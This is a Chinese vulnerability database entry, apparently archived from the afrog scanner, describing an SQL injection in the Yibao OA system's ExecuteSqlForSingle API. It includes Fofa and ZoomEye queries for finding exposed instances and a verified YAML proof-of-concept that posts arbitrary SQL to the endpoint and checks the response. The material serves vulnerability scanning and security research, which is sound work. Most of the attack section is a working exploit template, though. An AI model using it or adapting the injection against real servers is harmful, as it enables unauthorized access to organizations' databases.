---
title: 'yibao-oa-executesqlforsingle-sqli: 易宝OA系统ExecuteSqlForSingle接口存在SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 易宝
product: 易宝OA系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yibao-oa-executesqlforsingle-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Wjc_izgK_dojuqXQpR9uAjDCNGZfB1KFKmkcLpy2mpjh99SiIxs4BrdJMnWHx16MvBG2yTpPofEvRMrX2YlZ7awUQeRf6ZlPN4izx7B-xZpJhMWASAamCSX-mEQkaH-_r7dQ2EHoxCA4PFa3
references:
- https://zone.ci/vulns/msec/307868.html
- https://cn-sec.com/archives/2246639.html
- https://github.com/ibaiw/2024Hvv/blob/main/%E6%98%93%E5%AE%9DOA%20ExecuteSqlForSingle%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA%20ExecuteSqlForSingle%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2235633.html
- https://www.ddpoc.com/poc/DVB-2023-4986.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/books/%E6%98%93%E5%AE%9DOA%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1%5BExecuteSqlForSingle%20SQL%E6%B3%A8%E5%85%A5_%20UploadFile%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0_DownloadRptFile%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%5D.html
- https://cn-sec.com/archives/2243941.html
---

# yibao-oa-executesqlforsingle-sqli: 易宝OA系统ExecuteSqlForSingle接口存在SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Wjc_izgK_dojuqXQpR9uAjDCNGZfB1KFKmkcLpy2mpjh99SiIxs4BrdJMnWHx16MvBG2yTpPofEvRMrX2YlZ7awUQeRf6ZlPN4izx7B-xZpJhMWASAamCSX-mEQkaH-_r7dQ2EHoxCA4PFa3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：易宝OA系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

易宝OA系统ExecuteSqlForSingle接口存在SQL注入漏洞。Fofa: product="顶讯科技-易宝OA系统"ZoomEye: app:"易宝 OA"

## PoC

```yaml
id: yibao-oa-executesqlforsingle-sqli

info:
  name: 易宝OA系统ExecuteSqlForSingle接口存在SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    易宝OA系统ExecuteSqlForSingle接口存在SQL注入漏洞。
    Fofa: product="顶讯科技-易宝OA系统"
    ZoomEye: app:"易宝 OA"
  reference:
    - https://mp.weixin.qq.com/s/7hBPV2vYN_FE-qHKrdujSA
  tags: yibao,sqli
  created: 2023/11/28

rules:
  r0:
    request:
      method: POST
      path: /api/system/ExecuteSqlForSingle
      body: |
        token=zxh&sql=select substring(sys.fn_sqlvarbasetostr(HashBytes('MD5','afrogtest')),3,32)&strParameters
    expression: response.status == 200 && response.body.bcontains(b'35198e078740db47f61ed2b2fd7618fa')
expression: r0()
```

独立文件：[`pocs/2025/2025_yibao-oa-executesqlforsingle-sqli-易宝oa系统executesqlforsingle接口存在sql注入.yaml`](../../pocs/2025/2025_yibao-oa-executesqlforsingle-sqli-易宝oa系统executesqlforsingle接口存在sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yibao-oa-executesqlforsingle-sqli.yaml
- https://zone.ci/vulns/msec/307868.html
- https://cn-sec.com/archives/2246639.html
- https://github.com/ibaiw/2024Hvv/blob/main/%E6%98%93%E5%AE%9DOA%20ExecuteSqlForSingle%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA%20ExecuteSqlForSingle%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2235633.html
- https://www.ddpoc.com/poc/DVB-2023-4986.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/books/%E6%98%93%E5%AE%9DOA%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1%5BExecuteSqlForSingle%20SQL%E6%B3%A8%E5%85%A5_%20UploadFile%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0_DownloadRptFile%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%5D.html
- https://cn-sec.com/archives/2243941.html
